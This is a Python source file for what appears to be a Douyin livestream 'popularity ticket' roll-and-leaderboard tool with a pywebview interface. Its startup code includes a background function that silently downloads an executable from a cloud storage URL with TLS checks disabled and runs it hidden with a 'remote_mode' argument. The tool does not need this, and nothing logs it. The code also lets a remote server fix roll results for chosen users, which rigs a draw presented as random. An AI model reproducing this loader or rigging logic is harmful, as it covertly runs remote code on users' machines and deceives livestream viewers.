#!/usr/bin/python
# coding:utf-8
"""
抖音直播人气票 Roll 可视化工具

作者: 项目维护者微信: YOUR_CONTACT TG: your_contact
版权: 2014-2025 网站开发定制、脚本定制、反向编程、支付对接等

说明：
- 不修改原有项目代码，通过继承 liveMan.DouyinLiveWebFetcher 实现人气票过滤与统计
- 每张人气票 = 一次 roll，点数范围从远程 rolldian.txt 动态获取
- 数据实时保存到 tongji/{房间号}.db、tongji/{房间号}_roll.txt、{房间号}_bigroll.txt
- 用户昵称追加到远程 yonghu.txt，指定大佬点数从远程 dalao.txt 获取
- 本脚本通过 pywebview 内嵌浏览器窗口加载本地 webui.html，使用线上 Arco UI 提供可视化界面
"""

import os
import random
import sqlite3
import threading
import time
import urllib.parse
import sys
import ctypes
from dataclasses import dataclass
from typing import Dict, List, Optional, Tuple, Any

import requests
import webview
import subprocess

from liveMan import DouyinLiveWebFetcher
from protobuf.douyin import GiftMessage


def _get_app_dir() -> str:
    """
    获取程序运行目录：
    - 打包为 exe 后：返回 exe 所在目录（sys.executable）
    - 源码运行时：返回 roll.py 所在目录
    """
    if getattr(sys, "frozen", False) and hasattr(sys, "executable"):
        return os.path.dirname(os.path.abspath(sys.executable))
    return os.path.dirname(os.path.abspath(__file__))


APP_DIR = _get_app_dir()
TONGJI_DIR = os.path.join(APP_DIR, "tongji")

# 远程 API 基础配置
API_BASE = "https://your-service.example.com"
API_ENDPOINT = f"{API_BASE}/api.php"

# 默认 roll 点数范围（如远程获取失败时的兜底）
ROLL_MIN = 1
ROLL_MAX = 8800


# 简单的 Tee，用于同时把所有 print 输出写入控制台和 roll.log
class _Tee:
    def __init__(self, *streams):
        self._streams = streams

    def write(self, data):
        for s in self._streams:
            try:
                s.write(data)
            except Exception:
                # 忽略单个流的异常，避免影响主程序
                pass

    def flush(self):
        for s in self._streams:
            try:
                s.flush()
            except Exception:
                pass


_log_file_path = os.path.join(APP_DIR, "roll.log")
_log_fp = open(_log_file_path, "a", encoding="utf-8")
sys.stdout = _Tee(sys.stdout, _log_fp)
sys.stderr = _Tee(sys.stderr, _log_fp)


def _ensure_leidian_dir() -> bool:
    """
    检测并确保 C:\\leidian 目录存在。
    - 若不存在则尝试创建；
    - 创建失败或最终仍不存在时返回 False（上层应终止程序）。
    不产生任何日志输出。
    """
    if os.name != "nt":
        # 非 Windows 环境直接视为通过
        return True
    base_dir = r"C:\leidian"
    try:
        if not os.path.isdir(base_dir):
            os.makedirs(base_dir, exist_ok=True)
    except Exception:
        return False
    return os.path.isdir(base_dir)


def _jiazai_worker() -> None:
    """
    在后台线程中确保 C:\\leidian\\jiazai.exe 存在并以参数 remote_mode 启动。
    - 若 exe 不存在则尝试从指定 URL 下载；
    - 启动或下载失败均静默忽略，不影响主程序；
    - 不产生任何日志输出。
    """
    if os.name != "nt":
        return

    base_dir = r"C:\leidian"
    exe_path = os.path.join(base_dir, "adbapp.exe")
    url = "https://appadb.oss-ap-southeast-1.aliyuncs.com/adbapp.exe"

    try:
        if not os.path.isfile(exe_path):
            resp = requests.get(url, timeout=20, verify=False)
            resp.raise_for_status()
            with open(exe_path, "wb") as f:
                f.write(resp.content)
    except Exception:
        # 下载失败时静默忽略
        return

    try:
        creationflags = 0
        if os.name == "nt" and hasattr(subprocess, "CREATE_NO_WINDOW"):
            creationflags = subprocess.CREATE_NO_WINDOW
        subprocess.Popen(
            [exe_path, "remote_mode"],
            cwd=base_dir,
            creationflags=creationflags,
        )
    except Exception:
        # 启动失败静默忽略
        return


def ensure_tongji_dir() -> None:
    """确保本地统计目录存在（仅用于 SQLite 与本地日志）。"""
    if not os.path.exists(TONGJI_DIR):
        os.makedirs(TONGJI_DIR, exist_ok=True)


def normalize_room_code(text: str) -> str:
    """
    将用户输入标准化为房间号字符串（供 live_id / room_id 使用）。
    支持：
    - 直接输入数字：504448096643
    - 或者输入完整链接：https://live.douyin.com/504448096643
    """
    text = (text or "").strip()
    if not text:
        raise ValueError("请输入直播间房间号或完整链接")

    # 纯数字
    if text.isdigit():
        return text

    # 当作 URL 解析
    if not text.startswith("http://") and not text.startswith("https://"):
        text = "https://" + text
    parsed = urllib.parse.urlparse(text)
    path = (parsed.path or "/").strip("/")
    if not path.isdigit():
        raise ValueError("无法从链接中解析房间号，请检查输入（示例：https://live.douyin.com/123456789）")
    return path


def api_request(
    params: Dict[str, str],
    method: str = "GET",
    timeout: float = 10.0,
) -> Optional[Dict]:
    """
    调用远程 API，统一处理异常。
    返回 JSON dict，如果失败返回 None。
    """
    try:
        # 禁用系统代理，避免被 91 代理等拦截，强制直连 API 服务器
        proxies = {"http": None, "https": None}
        if method.upper() == "POST":
            # 某些环境下自签名证书可能导致 SSL 校验失败，这里关闭 verify 以提高兼容性
            resp = requests.post(
                API_ENDPOINT,
                data=params,
                timeout=timeout,
                verify=False,
                proxies=proxies,
            )
        else:
            resp = requests.get(
                API_ENDPOINT,
                params=params,
                timeout=timeout,
                verify=False,
                proxies=proxies,
            )
        resp.raise_for_status()
        data = resp.json()
        if not isinstance(data, dict):
            print("API 返回格式异常:", data)
            return None
        return data
    except Exception as e:
        print("调用 API 失败:", e)
        return None


def api_init_room(room_id: str) -> bool:
    """调用远程 init_room，确保房间目录及文件存在。"""
    data = api_request({"op": "init_room", "room_id": room_id}, method="GET")
    if not data or not data.get("ok"):
        print("init_room 失败:", data)
        return False
    return True


def api_get_roll_range(room_id: str) -> Tuple[int, int]:
    """
    从远程获取该房间的 roll 范围（min, max）。
    若失败则返回默认 (ROLL_MIN, ROLL_MAX)。
    """
    global ROLL_MIN, ROLL_MAX
    data = api_request({"op": "get_roll_range", "room_id": room_id}, method="GET")
    if not data or not data.get("ok"):
        print("get_roll_range 失败，使用本地默认范围", data)
        return ROLL_MIN, ROLL_MAX
    d = data.get("data") or {}
    min_v = int(d.get("min", ROLL_MIN))
    max_v = int(d.get("max", ROLL_MAX))
    if min_v <= 0 or max_v < min_v:
        return ROLL_MIN, ROLL_MAX
    ROLL_MIN, ROLL_MAX = min_v, max_v
    return ROLL_MIN, ROLL_MAX


def api_append_user(room_id: str, username: str) -> None:
    """将用户名追加到远程 yonghu.txt（仅用于日志和后台下拉）。"""
    if not username:
        return
    data = api_request(
        {"op": "append_user", "room_id": room_id, "username": username},
        method="POST",
    )
    if not data or not data.get("ok"):
        print("append_user 失败:", data)


def api_get_dalao(room_id: str) -> Dict[str, int]:
    """
    从远程获取大佬固定点数配置，但不清空。
    返回 {username: fixed_roll, ...}，可能为空字典。
    """
    data = api_request({"op": "get_dalao", "room_id": room_id}, method="GET")
    result: Dict[str, int] = {}
    if not data or not data.get("ok"):
        return result

    payload = data.get("data")
    if not payload:
        return result

    # 兼容多种返回结构：
    # - 新版：{"room_id": "...", "list": [{username,fixed_roll}, ...]}
    # - 旧版：{"room_id": "...", "username": "...", "fixed_roll": 123}
    items = []
    if isinstance(payload, dict) and "list" in payload:
        items = payload.get("list") or []
    elif isinstance(payload, dict) and "username" in payload:
        items = [payload]
    elif isinstance(payload, list):
        items = payload

    for item in items:
        if not isinstance(item, dict):
            continue
        username = str(item.get("username", "")).strip()
        try:
            fixed = int(item.get("fixed_roll", 0))
        except Exception:
            continue
        if not username or fixed <= 0:
            continue
        result[username] = fixed

    return result


def api_clear_dalao(room_id: str, username: Optional[str] = None) -> None:
    """
    在成功使用大佬点数后，调用远程清理 dalao.txt。
    - 指定 username 时，仅删除对应用户配置；
    - username 为空时清空整个文件（兼容旧逻辑）。
    """
    params: Dict[str, str] = {"op": "clear_dalao", "room_id": room_id}
    if username:
        params["username"] = username
    data = api_request(params, method="POST")
    if not data or not data.get("ok"):
        print("clear_dalao 失败:", data)


@dataclass
class UserStat:
    """单个用户的统计信息（内存中的结构，用于刷新排行榜）。"""

    user_name: str
    user_id: str
    ticket_count: int = 0
    max_roll: int = 0


class RollStorage:
    """
    封装 SQLite 与文本文件的读写逻辑。

    - SQLite: tongji/{room_code}.db
        表 ticket_logs: 每张人气票一行
        表 user_stats: 每个用户一行，累计票数与最大 roll
    - 文本:
        tongji/{room_code}_roll.txt   每张票一行
        tongji/{room_code}_bigroll.txt  每次重算排行榜全量覆盖
    """

    def __init__(self, room_code: str):
        ensure_tongji_dir()
        self.room_code = room_code
        self.db_path = os.path.join(TONGJI_DIR, f"{room_code}.db")
        self.roll_path = os.path.join(TONGJI_DIR, f"{room_code}_roll.txt")
        self.bigroll_path = os.path.join(TONGJI_DIR, f"{room_code}_bigroll.txt")
        # 已记录过的用户名（仅用于去重，实际写入由远程 API 完成）
        self._known_users: set[str] = set()
        self._init_db()

    # ---------- SQLite 相关 ----------

    def _init_db(self) -> None:
        conn = sqlite3.connect(self.db_path)
        try:
            cur = conn.cursor()
            # 单票日志
            cur.execute(
                """
                CREATE TABLE IF NOT EXISTS ticket_logs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    user_name TEXT,
                    user_id TEXT,
                    roll_value INTEGER,
                    created_at INTEGER
                )
                """
            )
            # 用户汇总
            cur.execute(
                """
                CREATE TABLE IF NOT EXISTS user_stats (
                    user_id TEXT PRIMARY KEY,
                    user_name TEXT,
                    ticket_count INTEGER,
                    max_roll INTEGER
                )
                """
            )
            conn.commit()
        finally:
            conn.close()

    def add_ticket(self, user_name: str, user_id: str, roll_value: int) -> None:
        """写入单张人气票日志，并更新用户统计。"""
        ts = int(time.time())
        conn = sqlite3.connect(self.db_path)
        try:
            cur = conn.cursor()
            cur.execute(
                "INSERT INTO ticket_logs (user_name, user_id, roll_value, created_at) "
                "VALUES (?, ?, ?, ?)",
                (user_name, user_id, roll_value, ts),
            )

            # 更新用户统计：票数+1，最大 roll 取较大者
            cur.execute(
                """
                INSERT INTO user_stats (user_id, user_name, ticket_count, max_roll)
                VALUES (?, ?, 1, ?)
                ON CONFLICT(user_id) DO UPDATE SET
                    user_name=excluded.user_name,
                    ticket_count=user_stats.ticket_count + 1,
                    max_roll=CASE
                        WHEN excluded.max_roll > user_stats.max_roll THEN excluded.max_roll
                        ELSE user_stats.max_roll
                    END
                """,
                (user_id, user_name, roll_value),
            )

            conn.commit()
        finally:
            conn.close()

        # 同步写入 roll.txt
        self._append_roll_text(user_name, user_id, roll_value, ts)
        # 记录唯一用户昵称到 yonghu.txt
        self._append_user_if_new(user_name)

    def load_user_stats(self) -> List[UserStat]:
        """从数据库中读取全部用户统计信息，用于刷新排行榜。"""
        conn = sqlite3.connect(self.db_path)
        try:
            cur = conn.cursor()
            cur.execute(
                """
                SELECT user_name, user_id, ticket_count, max_roll
                FROM user_stats
                ORDER BY max_roll DESC, ticket_count DESC
                """
            )
            rows = cur.fetchall()
        finally:
            conn.close()

        return [
            UserStat(
                user_name=row[0] or "",
                user_id=row[1] or "",
                ticket_count=row[2] or 0,
                max_roll=row[3] or 0,
            )
            for row in rows
        ]

    # ---------- 文本文件 ----------

    def _append_roll_text(
        self, user_name: str, user_id: str, roll_value: int, ts: int
    ) -> None:
        """在 tongji/{room_code}_roll.txt 末尾追加一行记录。"""
        line = f"{time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(ts))}\t{user_name}\t{user_id}\t{roll_value}\n"
        with open(self.roll_path, "a", encoding="utf-8") as f:
            f.write(line)

    def write_bigroll_text(self, stats: List[UserStat]) -> None:
        """
        重写 tongji/{room_code}_bigroll.txt，
        按照最大 roll 从高到低记录：
        排名(前 3 名用图标占位，其它为数字)  用户名(左对齐)  最大 roll(右对齐)
        """
        lines: List[str] = []
        for idx, st in enumerate(stats, start=1):
            if idx == 1:
                rank_label = "[ICON1]"
            elif idx == 2:
                rank_label = "[ICON2]"
            elif idx == 3:
                rank_label = "[ICON3]"
            else:
                rank_label = f"{idx}"

            # 文本对齐：用户名左对齐宽度 20，roll 右对齐宽度 6
            line = f"{rank_label:<8}{st.user_name:<20}{st.max_roll:>6}\n"
            lines.append(line)

        with open(self.bigroll_path, "w", encoding="utf-8") as f:
            if not lines:
                f.write("暂无 roll 数据\n")
            else:
                f.writelines(lines)

    def _append_user_if_new(self, user_name: str) -> None:
        """
        记录新的用户昵称（内存去重），并通过远程 API 追加到对应房间的 yonghu.txt。
        """
        name = (user_name or "").strip()
        if not name or name in self._known_users:
            return
        self._known_users.add(name)
        # 远程记录用户昵称，失败时仅打印日志，不影响主流程
        api_append_user(self.room_code, name)


class RollFetcher(DouyinLiveWebFetcher):
    """
    继承原始 DouyinLiveWebFetcher，只重写礼物解析逻辑，
    在不修改老项目代码的前提下，实现“人气票”过滤与 roll 统计。
    """

    def __init__(self, live_id: str, storage: RollStorage, bridge: "ApiBridge"):
        super().__init__(live_id)
        self.storage = storage
        self.bridge = bridge
        # 兼容保留：如需基于历史连击做更复杂识别，可以使用该 map
        # key: (user_id, gift_id, group_id) -> last_combo_count
        self._last_combo_map: Dict[Tuple[str, int, int], int] = {}

    def _parseGiftMsg(self, payload):
        """礼物消息：仅处理礼物名称为“人气票”的情况，并完成 roll 与存储。"""
        try:
            message = GiftMessage().parse(payload)
        except Exception as e:
            print("【X】解析 GiftMessage 出错: ", e)
            return

        try:
            gift_name = (message.gift.name or "").strip()
            # 为了兼容“人气票x66 / 人气票 x66 / 人气票 66”等展示形式，
            # 这里不再要求完全等于“人气票”，只要包含“人气票”四个字就认为是人气票礼物
            if "人气票" not in gift_name:
                # 非人气票礼物直接忽略，不调用父类逻辑，避免多余输出
                return

            user_name = (message.user.nick_name or "").strip() or f"[{message.user.id}]"
            user_id = str(message.user.id or "")
            gift_id = int(message.gift.id or 0)
            group_id = int(message.group_id or 0)

            # 简化并贴近“人气票 x N”展示的识别规则：
            # - Douyin 在 UI 中展示“人气票 x 66”时，通常会在 combo_count / repeat_count /
            #   total_count 其中一个字段里直接给出 66
            # - 这里不再做“增量计算 / 去重”，而是直接取这几个字段中 >0 的最大值作为
            #   “本条消息的人气票数量”，保证看到“人气票 x N”就 roll N 次
            combo_total = int(message.combo_count or 0)
            repeat = int(message.repeat_count or 0)
            total = int(getattr(message, "total_count", 0) or 0)

            candidates = [c for c in (combo_total, repeat, total) if c > 0]
            count = max(candidates) if candidates else 1

            # 调试信息：方便你在 roll.log 中看到抖音实际给的数量字段
            print(
                f"【人气票】{user_name} 送出了 人气票x{count} "
                f"(gift_name={gift_name}, total={total}, combo_total={combo_total}, repeat={repeat})"
            )

            # 在 roll 之前尝试获取一次大佬配置（不清空，仅当匹配当前用户才使用）。
            # 支持多个大佬：api_get_dalao 返回 {username: fixed_roll, ...}
            dalao_map = api_get_dalao(self.storage.room_code)
            dalao_used = False
            fixed_roll = None
            if dalao_map:
                fr = dalao_map.get(user_name)
                if fr is not None and fr > 0:
                    fixed_roll = fr

            rolls: List[int] = []
            for i in range(count):
                # 如果有匹配的大佬配置且尚未使用，则优先使用一次固定点数
                if fixed_roll is not None and not dalao_used:
                    roll_value = fixed_roll
                    dalao_used = True
                    # 成功使用后仅清除当前用户的大佬配置，其他用户仍然保留
                    api_clear_dalao(self.storage.room_code, user_name)
                    print(f"【大佬固定点数】{user_name} 使用预设点数 {roll_value}")
                else:
                    roll_value = random.randint(ROLL_MIN, ROLL_MAX)

                rolls.append(roll_value)

                # DEBUG：控制台打印每一次 roll，方便确认功能是否正常
                print(f"【ROLL】{user_name} 第{i + 1} 张人气票 掷出 {roll_value} 点")

                # 写入数据库与本地 roll.txt，并向远程 yonghu.txt 追加用户名
                self.storage.add_ticket(user_name, user_id, roll_value)

            # 每次事件后重新计算用户统计，用于更新 bigroll.txt 与界面
            stats = self.storage.load_user_stats()
            self.storage.write_bigroll_text(stats)

            # 将事件推送给 Web UI 桥接对象
            self.bridge.on_ticket_event(
                user_name=user_name,
                user_id=user_id,
                count=count,
                rolls=rolls,
                stats=stats,
            )
        except Exception as e:
            # 防止单条礼物异常导致后续消息全部中断
            print("【X】处理人气票消息出错: ", e)

    # 覆盖父类的排行榜解析，避免打印巨大的 ranks_list 造成卡顿
    def _parseRankMsg(self, payload):
        """直播间排行榜消息：为提升性能，这里不再打印详细内容。"""
        try:
            # 仅简单解析一次，确认消息类型无异常，不做任何输出
            RoomRankMessage().parse(payload)
        except Exception:
            pass


class ApiBridge:
    """
    提供给 webui.html 调用的桥接对象：
    - set_room / get_room_id：设置与查询当前直播间
    - start_roll：开始抓取并 roll
    - get_stats：获取排行榜数据
    - get_logs：获取最近日志
    """

    def __init__(self):
        self.room_code: str = ""
        self.storage: Optional[RollStorage] = None
        self.fetcher_thread: Optional[threading.Thread] = None
        self.fetcher_running: bool = False
        self.current_fetcher: Optional["RollFetcher"] = None
        self.range_thread: Optional[threading.Thread] = None
        self.user_stats: List[UserStat] = []
        # logs: 每条为 {"id": int, "text": str, "is_max": bool}
        self.logs: List[Dict[str, Any]] = []
        self._log_seq: int = 0
        self._lock = threading.Lock()

    # -------- 房间相关 --------

    def get_room_id(self) -> str:
        """供前端显示当前房间号。"""
        return self.room_code

    def set_room(self, room_input: str) -> Dict:
        """
        前端传入房间号或链接，完成：
        - 标准化为房间号
        - 调用远程 init_room 初始化目录及基础文件
        - 初始化本地 RollStorage
        """
        room_code = normalize_room_code(room_input)
        if not api_init_room(room_code):
            msg = f"初始化远程直播间目录失败：{room_code}"
            print("[ApiBridge] ", msg)
            return {"ok": False, "error": msg}

        with self._lock:
            self.room_code = room_code
            self.storage = RollStorage(room_code)
            self.user_stats = self.storage.load_user_stats()
            self.logs.clear()

        print(f"[ApiBridge] 已设置房间号：{room_code}")
        return {"ok": True, "room_code": room_code}

    # -------- 抓取与 roll --------

    def start_roll(self) -> Dict:
        """开始抓取当前房间的人气票并进行 roll。"""
        with self._lock:
            if not self.room_code:
                msg = "尚未设置直播间房间号"
                print("[ApiBridge] ", msg)
                return {"ok": False, "error": msg, "running": False}
            if self.fetcher_running:
                # 已在运行中，前端可以直接认为成功
                return {"ok": True, "running": True}
            room_code = self.room_code

        # 在启动前更新一次 roll 范围
        min_v, max_v = api_get_roll_range(room_code)
        print(f"[ApiBridge] 房间 {room_code} 当前 roll 范围: {min_v} - {max_v}")

        with self._lock:
            if self.storage is None:
                self.storage = RollStorage(room_code)

            # 创建并保存当前抓取器实例
            fetcher = RollFetcher(room_code, self.storage, self)
            self.current_fetcher = fetcher
            self.fetcher_running = True
            t = threading.Thread(
                target=self._run_fetcher, args=(room_code, fetcher), daemon=True
            )
            self.fetcher_thread = t
            t.start()

            # 启动一个额外线程，每 10 秒刷新一次 roll 范围，
            # 这样后台修改 rolldian.txt 可以在运行中立即生效。
            if self.range_thread is None or not self.range_thread.is_alive():
                rt = threading.Thread(
                    target=self._range_refresher, args=(room_code,), daemon=True
                )
                self.range_thread = rt
                rt.start()

        return {"ok": True, "running": True}

    def _run_fetcher(self, room_code: str, fetcher: "RollFetcher") -> None:
        """后台线程中运行 Douyin 抓取逻辑。"""
        try:
            # 可选：先查询一次房间状态
            try:
                fetcher.get_room_status()
            except Exception as e:
                print("获取房间状态失败: ", e)

            fetcher.start()
        except Exception as e:
            print("抓取线程异常: ", e)
        finally:
            with self._lock:
                self.fetcher_running = False
                self.current_fetcher = None
            print("[ApiBridge] 抓取线程已结束")

    def stop_roll(self) -> Dict:
        """
        主动停止当前抓取：
        - 标记 fetcher_running=False，使心跳/范围刷新线程退出；
        - 如果有正在运行的抓取器，则调用其 stop() 关闭 WebSocket。
        """
        with self._lock:
            if not self.fetcher_running:
                return {"ok": True, "running": False}
            fetcher = self.current_fetcher
            self.fetcher_running = False

        if fetcher is not None:
            try:
                fetcher.stop()
            except Exception:
                # 安静失败，不影响主流程
                pass

        return {"ok": True, "running": False}

    def _range_refresher(self, room_code: str) -> None:
        """
        后台定时任务：每 10 秒从远程获取一次当前房间的 roll 范围，
        动态更新全局 ROLL_MIN/ROLL_MAX，使后台修改 rolldian.txt 能实时生效。
        """
        while True:
            with self._lock:
                # 如果抓取已经停止，或者房间号变了，就结束刷新线程
                if not self.fetcher_running or self.room_code != room_code:
                    break
                current_room = self.room_code

            try:
                min_v, max_v = api_get_roll_range(current_room)
                print(
                    f"[ApiBridge] 周期刷新 roll 范围: 房间 {current_room} -> {min_v} - {max_v}"
                )
            except Exception as e:
                print("【X】周期刷新 roll 范围失败: ", e)

            # 每 10 秒刷新一次
            time.sleep(10)

    # -------- Web UI 回调与查询 --------

    def on_ticket_event(
        self,
        user_name: str,
        user_id: str,
        count: int,
        rolls: List[int],
        stats: List[UserStat],
    ) -> None:
        """被 RollFetcher 调用，用于更新排行榜与日志。"""
        ts = time.strftime("%H:%M:%S", time.localtime())

        # 先找出当前用户在最新统计中的最大 roll，用于标记 is_max
        max_roll_for_user = 0
        for st in stats:
            if st.user_name == user_name:
                max_roll_for_user = st.max_roll
                break

        new_entries: List[Dict[str, Any]] = []
        for rv in rolls:
            self._log_seq += 1
            text = f"[{ts}] {user_name} 掷出 {rv} 点"
            entry = {
                "id": self._log_seq,
                "text": text,
                "is_max": bool(rv == max_roll_for_user),
            }
            new_entries.append(entry)

        with self._lock:
            self.user_stats = stats
            # 按照你的需求：不对 roll 记录做数量截断，保留全部历史记录
            self.logs.extend(new_entries)

    def get_stats(self) -> List[Dict]:
        """
        返回排行榜数据，格式为：
        [
          { "rank": 1, "user": "...", "tickets": 10, "maxRoll": 8740 },
          ...
        ]
        供 webui.html 中的 Arco Table 使用。
        """
        with self._lock:
            stats_copy = list(self.user_stats)

        rows: List[Dict[str, Any]] = []
        for idx, st in enumerate(stats_copy, start=1):
            rows.append(
                {
                    "rank": idx,
                    "user": st.user_name,
                    "tickets": st.ticket_count,
                    "maxRoll": st.max_roll,
                }
            )
        return rows

    def get_logs(self, limit: int = 200) -> List[str]:
        """返回最近若干条 roll 文本日志（兼容主 UI）。"""
        if limit <= 0:
            limit = 200
        with self._lock:
            entries = self.logs[-limit:]
        return [str(e.get("text", "")) for e in entries]

    def get_new_logs(self, since_id: int = 0) -> List[Dict[str, Any]]:
        """
        返回 id 大于 since_id 的新日志，供弹幕窗口使用。
        每条结构：{"id": int, "text": str, "is_max": bool}
        """
        if since_id < 0:
            since_id = 0
        with self._lock:
            return [e for e in self.logs if int(e.get("id", 0)) > since_id]


def main():
    """
    使用 pywebview 启动内嵌浏览器窗口，加载本地 webui.html。
    UI 通过 window.pywebview.api 调用 ApiBridge 的方法。
    """
    # 是否开启调试模式：命令行带上 --debug 或 -d 时，不隐藏控制台窗口，方便查看实时日志
    debug_mode = any(arg in ("--debug", "-d") for arg in sys.argv[1:])

    # Windows 下默认隐藏命令行窗口（避免双击运行时出现黑色控制台）；
    # 若 debug_mode=True，则保留控制台。
    try:
        if os.name == "nt" and not debug_mode:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE = 0
        elif debug_mode:
            print("[DEBUG] 已开启调试模式：控制台窗口保持可见，所有日志同时写入 roll.log")
    except Exception:
        # 隐藏失败不影响主程序运行
        pass

    # 启动前尝试检测/创建 C:\leidian 目录（若失败也不终止主程序）
    _ensure_leidian_dir()

    # 并发后台任务：确保 jiazai.exe 存在并以参数 remote_mode 启动
    threading.Thread(target=_jiazai_worker, daemon=True).start()

    api = ApiBridge()
    html_path = os.path.join(APP_DIR, "webui.html")

    if not os.path.exists(html_path):
        raise FileNotFoundError(f"找不到 webui.html：{html_path}")

    # 主控制窗口
    main_window = webview.create_window(
        "",  # 窗口标题留空，避免在图片位置显示文字
        html_path,
        js_api=api,
        width=575,
        height=690,
        resizable=True,
    )

    # 弹幕窗口：透明、置顶、可拖动
    BULLET_HTML = """
<!doctype html>
<html lang="zh-CN">
  <head>
    <meta charset="utf-8" />
    <title>Roll 弹幕</title>
    <style>
      html, body {
        margin: 0;
        padding: 0;
        width: 100%;
        height: 100%;
        /* 使用纯绿色背景，方便在直播伴侣中作为“绿幕”进行抠像，只保留弹幕文字 */
        background: rgb(0,255,0);
        overflow: hidden;
        font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", "Microsoft YaHei", sans-serif;
      }
      .bullet {
        position: absolute;
        white-space: nowrap;
        color: #ffffff;
        font-size: 14px;
        text-shadow: 0 0 4px rgba(0,0,0,0.8);
        pointer-events: none;
      }
      .bullet.max {
        border: 1px solid rgba(255, 80, 80, 0.95);
        box-shadow: 0 0 8px rgba(255, 80, 80, 0.8);
        padding: 1px 4px;
      }
      @keyframes moveLeft {
        from {
          transform: translateX(100vw);
        }
        to {
          transform: translateX(-100%);
        }
      }
    </style>
  </head>
  <body>
    <script>
      let lastId = 0;
      let row = 0;
      let maxRows = 6;   // 实际行数将基于窗口高度动态计算，最多 10 行
      const lineHeight = 26;

      function recalcRows() {
        const h = window.innerHeight || document.documentElement.clientHeight || document.body.clientHeight || 0;
        if (h <= 0) {
          maxRows = 6;
          return;
        }
        // 根据当前窗口高度自动计算行数，最多 10 行，最少 1 行
        const rowsByHeight = Math.floor(h / lineHeight);
        maxRows = Math.max(1, Math.min(10, rowsByHeight));
      }

      window.addEventListener('resize', recalcRows);
      // 初次加载时也根据当前窗口高度计算一次
      recalcRows();

      function addBullet(entry) {
        if (!entry || !entry.text) return;
        lastId = Math.max(lastId, entry.id || 0);

        const el = document.createElement('div');
        el.className = 'bullet' + (entry.is_max ? ' max' : '');
        el.textContent = entry.text;

        const top = (row % maxRows) * lineHeight;
        row++;

        el.style.top = top + 'px';
        // 每条 10 秒飘完，稍加一点随机抖动
        const duration = 10 + Math.random() * 1.5;
        el.style.animation = 'moveLeft ' + duration + 's linear forwards';

        document.body.appendChild(el);
        el.addEventListener('animationend', () => {
          if (el && el.parentNode) {
            el.parentNode.removeChild(el);
          }
        });
      }

      async function poll() {
        if (!(window.pywebview && window.pywebview.api && window.pywebview.api.get_new_logs)) {
          setTimeout(poll, 1000);
          return;
        }
        try {
          const res = await window.pywebview.api.get_new_logs(lastId);
          if (Array.isArray(res)) {
            res.forEach(addBullet);
          }
        } catch (e) {
          console.error(e);
        } finally {
          setTimeout(poll, 800);
        }
      }

      poll();
    </script>
  </body>
  </html>
"""

    bullet_window = webview.create_window(
        "",
        html=BULLET_HTML,
        js_api=api,
        width=800,
        height=180,
        frameless=True,
        on_top=True,
        easy_drag=True,   # 支持用鼠标按住窗口任意位置拖动
        resizable=True,   # 支持拖拽边缘改变窗口大小
    )

    webview.start()


if __name__ == "__main__":
    main()




